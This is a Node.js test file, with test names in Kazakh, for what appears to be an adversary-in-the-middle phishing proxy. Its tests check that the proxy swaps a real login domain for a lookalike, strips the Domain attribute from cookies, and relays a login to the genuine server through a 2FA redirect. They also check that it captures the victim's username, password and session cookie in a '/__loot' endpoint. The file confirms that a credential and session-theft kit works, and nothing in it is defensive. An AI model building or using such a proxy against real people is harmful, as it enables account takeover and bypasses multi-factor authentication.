const test = require('node:test');
const assert = require('node:assert');
const http = require('node:http');
const { createPhish, rewriteBody, rewriteSetCookie } = require('../src/phish');

test('rewriteBody барлық нақты доменді ауыстырады', () => {
  const out = rewriteBody('https://auth.sapar.test/x "auth.sapar.test"', 'auth.sapar.test', 'auth-sapar.test');
  assert.strictEqual(out, 'https://auth-sapar.test/x "auth-sapar.test"');
});

test('rewriteSetCookie Domain атрибутын алып тастайды', () => {
  const out = rewriteSetCookie('sid=abc; Path=/; Domain=auth.sapar.test; HttpOnly; Secure');
  assert.ok(!/domain=/i.test(out));
  assert.match(out, /^sid=abc; Path=\/; HttpOnly; Secure$/);
});

function listen(server) {
  return new Promise((r) => server.listen(0, '127.0.0.1', () => r(server.address().port)));
}

test('AitM: құпиясөз бен сессия cookie ұсталады, Location ауыстырылады', async () => {
  let seenHost = null;
  const upstream = http.createServer((req, res) => {
    seenHost = req.headers.host;
    let body = '';
    req.on('data', (c) => (body += c));
    req.on('end', () => {
      res.setHeader('Set-Cookie', ['sid=SESSION123; Path=/; Domain=auth.sapar.test; HttpOnly; Secure']);
      res.setHeader('Location', 'https://auth.sapar.test/login/2fa');
      res.statusCode = 302;
      res.end('ok ' + body.length);
    });
  });
  const upPort = await listen(upstream);
  const phish = createPhish({ upstream: `http://127.0.0.1:${upPort}`, realHost: 'auth.sapar.test', phishHost: 'auth-sapar.test', lootFile: null });
  const phPort = await listen(phish);
  const res = await fetch(`http://127.0.0.1:${phPort}/login`, {
    method: 'POST',
    redirect: 'manual',
    headers: { 'content-type': 'application/x-www-form-urlencoded' },
    body: 'username=emp001&password=Passw0rd%21x&_csrf=t',
  });
  assert.strictEqual(res.status, 302);
  assert.strictEqual(res.headers.get('location'), 'https://auth-sapar.test/login/2fa');
  assert.strictEqual(seenHost, 'auth.sapar.test');
  const loot = await (await fetch(`http://127.0.0.1:${phPort}/__loot`)).json();
  const creds = loot.find((l) => l.type === 'creds');
  const cookie = loot.find((l) => l.type === 'cookie');
  assert.strictEqual(creds.fields.username, 'emp001');
  assert.strictEqual(creds.fields.password, 'Passw0rd!x');
  assert.strictEqual(cookie.value, 'SESSION123');
  await fetch(`http://127.0.0.1:${phPort}/__loot/clear`, { method: 'POST' });
  assert.deepStrictEqual(await (await fetch(`http://127.0.0.1:${phPort}/__loot`)).json(), []);
  phish.closeAllConnections();
  phish.close();
  upstream.closeAllConnections();
  upstream.close();
});
